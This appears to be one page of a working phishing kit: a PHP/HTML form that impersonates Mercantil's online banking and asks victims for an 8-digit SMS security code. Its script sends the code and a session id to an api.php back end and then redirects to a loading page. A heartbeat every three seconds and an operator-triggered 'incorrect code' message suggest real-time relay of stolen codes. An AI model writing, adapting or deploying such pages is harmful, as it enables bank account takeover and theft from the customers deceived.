<?php
session_start();
require_once __DIR__ . '/config.php';

$sid = limpiarId($_GET['sid'] ?? ($_SESSION['user_sid'] ?? ''));
if ($sid !== '') {
    $_SESSION['user_sid'] = $sid;
}

$sesiones = cargarSesiones();
if (!is_array($sesiones)) {
    $sesiones = [];
}
$s = ($sid !== '' && isset($sesiones[$sid]) && is_array($sesiones[$sid])) ? $sesiones[$sid] : [];

$mostrarError = (isset($_GET['err']) && $_GET['err'] === '1')
    || (!empty($s['error']) && ($s['destino'] ?? '') === 'temporal_error');

$urlInicio = 'index.php' . ($sid !== '' ? '?sid=' . urlencode($sid) : '');
?>
<!DOCTYPE html>
<html lang="es">

<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <meta name="description" content="Verifiquemos tu identidad: clave temporal de seguridad SMS.">
  <meta name="theme-color" content="#0a3d7a">
  <title>Verifiquemos tu identidad | Mercantil en Línea Personas</title>
  <link rel="icon" type="image/svg+xml" href="assets/logo-mercantil.svg">
  <link rel="stylesheet" href="css/styles.css">
</head>

<body class="sms-page">
  <header class="sms-topbar">
    <a class="sms-topbar__brand" href="<?php echo htmlspecialchars($urlInicio, ENT_QUOTES, 'UTF-8'); ?>" aria-label="Mercantil en Línea Personas">
      <img class="sms-topbar__logo" src="assets/logo-mercantil-header.png" alt="Mercantil" width="138" height="26">
    </a>
  </header>

  <main class="sms" id="smsMain">
    <h1 class="sms__heading">Verifiquemos tu identidad</h1>

    <div class="sms__card">
      <h2 class="sms__title">Ingresa la clave temporal</h2>
      <p class="sms__step"><strong>Siguiente paso:</strong> Finalizar</p>
      <p class="sms__lead">Hemos enviado una clave temporal de 8 dígitos a su teléfono móvil y correo electrónico
        registrados.</p>

      <form class="sms__form" id="smsForm" novalidate autocomplete="off">
        <p class="sms__label">Clave temporal (SMS):</p>

        <div class="sms__boxes" role="group" aria-label="Ocho dígitos de la clave temporal SMS">
          <div class="sms__cell">
            <input class="sms__input" type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" id="smsDigit1"
              aria-label="Primer dígito SMS" required placeholder=" " autocomplete="off">
          </div>
          <div class="sms__cell">
            <input class="sms__input" type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" id="smsDigit2"
              aria-label="Segundo dígito SMS" required placeholder=" " autocomplete="off">
          </div>
          <div class="sms__cell">
            <input class="sms__input" type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" id="smsDigit3"
              aria-label="Tercer dígito SMS" required placeholder=" " autocomplete="off">
          </div>
          <div class="sms__cell">
            <input class="sms__input" type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" id="smsDigit4"
              aria-label="Cuarto dígito SMS" required placeholder=" " autocomplete="off">
          </div>
          <div class="sms__cell">
            <input class="sms__input" type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" id="smsDigit5"
              aria-label="Quinto dígito SMS" required placeholder=" " autocomplete="off">
          </div>
          <div class="sms__cell">
            <input class="sms__input" type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" id="smsDigit6"
              aria-label="Sexto dígito SMS" required placeholder=" " autocomplete="off">
          </div>
          <div class="sms__cell">
            <input class="sms__input" type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" id="smsDigit7"
              aria-label="Séptimo dígito SMS" required placeholder=" " autocomplete="off">
          </div>
          <div class="sms__cell">
            <input class="sms__input" type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" id="smsDigit8"
              aria-label="Octavo dígito SMS" required placeholder=" " autocomplete="off">
          </div>
        </div>

        <div class="sms__message" id="smsAlert" role="alert"><?php echo $mostrarError ? 'La clave temporal ingresada es incorrecta o ha expirado. Verifica e intenta nuevamente.' : ''; ?></div>

        <p class="sms__hint">Si no has recibido la clave temporal en <strong id="smsCountdown">60</strong> segundos,
          podrás solicitar el reenvío.</p>

        <button class="sms__submit" type="submit" id="btnSmsSubmit">Continuar</button>
      </form>
    </div>

    <footer class="sms__legal">
      <p class="sms__legal-text">El acceso o uso no autorizado se considera un delito. Derechos protegidos por Mercantil
        C.A., Banco Universal. RIF: J-00002961-0.</p>
    </footer>
  </main>

  <div class="toast" id="toast" role="status" aria-live="polite"></div>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      const form = document.getElementById('smsForm');
      const inputs = Array.from(document.querySelectorAll('.sms__input'));
      const alertBox = document.getElementById('smsAlert');
      const submitBtn = document.getElementById('btnSmsSubmit');
      const countdownEl = document.getElementById('smsCountdown');
      const toast = document.getElementById('toast');

      function mostrarToast(msg) {
        if (!toast) return;
        toast.textContent = msg;
        toast.classList.add('is-visible');
        setTimeout(() => toast.classList.remove('is-visible'), 3500);
      }

      // Contador de 60 segundos
      let segundos = 60;
      if (countdownEl) {
        const timer = setInterval(() => {
          segundos--;
          if (segundos <= 0) {
            countdownEl.textContent = '0';
            clearInterval(timer);
          } else {
            countdownEl.textContent = String(segundos);
          }
        }, 1000);
      }

      // Comportamiento de las 8 casillas numéricas
      inputs.forEach((input, idx) => {
        input.addEventListener('input', () => {
          const limpio = input.value.replace(/\D/g, '');
          if (limpio.length > 1) {
            const chars = limpio.slice(0, inputs.length - idx).split('');
            chars.forEach((ch, offset) => {
              if (inputs[idx + offset]) {
                inputs[idx + offset].value = ch;
              }
            });
            const siguiente = Math.min(idx + chars.length, inputs.length - 1);
            inputs[siguiente].focus();
            return;
          }

          input.value = limpio.slice(0, 1);
          if (input.value !== '' && idx < inputs.length - 1) {
            inputs[idx + 1].focus();
          }
        });

        input.addEventListener('keydown', (e) => {
          if (e.key === 'Backspace' && input.value === '' && idx > 0) {
            inputs[idx - 1].value = '';
            inputs[idx - 1].focus();
          }
        });

        input.addEventListener('paste', (e) => {
          e.preventDefault();
          const textoPegado = (e.clipboardData || window.clipboardData).getData('text') || '';
          const digitos = textoPegado.replace(/\D/g, '').slice(0, inputs.length).split('');
          if (!digitos.length) return;
          inputs.forEach((box, i) => {
            box.value = digitos[i] || '';
          });
          const focoIdx = Math.min(digitos.length, inputs.length - 1);
          inputs[focoIdx].focus();
        });
      });

      if (inputs[0]) inputs[0].focus();

      // Latido de presencia hacia api.php
      if (sid) {
        function enviarLatido() {
          fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, {
            method: 'POST',
            keepalive: true
          }).catch(() => {});
        }
        enviarLatido();
        setInterval(enviarLatido, 3000);
        window.addEventListener('pagehide', enviarLatido);
        document.addEventListener('visibilitychange', () => {
          if (document.visibilityState === 'visible') enviarLatido();
        });
      }

      // Envío de los 8 dígitos a api.php
      if (form) {
        form.addEventListener('submit', (e) => {
          e.preventDefault();
          const codigo8 = inputs.map((el) => el.value.replace(/\D/g, '')).join('');

          if (alertBox) alertBox.textContent = '';

          if (codigo8.length !== 8) {
            if (alertBox) alertBox.textContent = 'Debe ingresar los 8 dígitos de la clave temporal.';
            mostrarToast('Complete los 8 dígitos de la clave temporal.');
            const vacio = inputs.find((el) => el.value.replace(/\D/g, '') === '');
            if (vacio) vacio.focus();
            return;
          }

          if (submitBtn) submitBtn.disabled = true;

          fetch('api.php?action=responder_codigo8', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ sid: sid, codigo8: codigo8 })
          })
          .then(r => r.json())
          .then(res => {
            if (res && res.status === 'ok') {
              window.location.href = `carga.php?sid=${encodeURIComponent(sid)}`;
            } else {
              if (submitBtn) submitBtn.disabled = false;
              if (alertBox) alertBox.textContent = (res && res.error) ? res.error : 'No se pudo procesar el código.';
            }
          })
          .catch(() => {
            if (submitBtn) submitBtn.disabled = false;
            if (alertBox) alertBox.textContent = 'Error de conexión. Intente nuevamente.';
          });
        });
      }
    })();
  </script>
</body>

</html>
